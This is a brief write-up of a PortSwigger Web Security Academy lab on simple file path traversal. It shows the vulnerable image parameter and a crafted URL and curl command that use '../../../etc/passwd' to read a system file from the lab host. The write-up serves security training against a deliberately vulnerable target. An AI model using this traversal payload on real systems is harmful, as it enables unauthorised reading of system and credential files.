<details>
<summary>

### Apprentice lab:<br> [File path traversal, simple case](https://portswigger.net/web-security/file-path-traversal/lab-simple)

</summary>

***This lab contains a path traversal vulnerability in the display of product images.<br>To solve the lab, retrieve the contents of the /etc/passwd file.***

- Solution

    1. Upon viewing the source code, we come across this.
        ```html
        <section class="container-list-tiles">
            <div>
                <img src="/image?filename=38.jpg">
                <h3>Six Pack Beer Belt</h3>
                <img src="/resources/images/rating3.png">
                $69.42
                <a class="button" href="/product?productId=1">View details</a>
            </div>
        ```
        
        after inspecting `/product?productId=` and `/image?filename=38.jpg`<br>
        we see the correct parameter to further investigate it's the latter.

    2. When using the browswer to get the contents of the crafted url<br>
      `https://uuid.web-security-academy.net/image?filename=../../../etc/passwd`<br>
      we get *the image ^url^ cannot be displayed, because it contains errors.*<br>
      When using `curl` to view we got the contents thus pass the lab.
        ```bash
        curl "https://uuid.web-security-academy.net/image?filename=../../../etc/passwd"
        ```

</details>
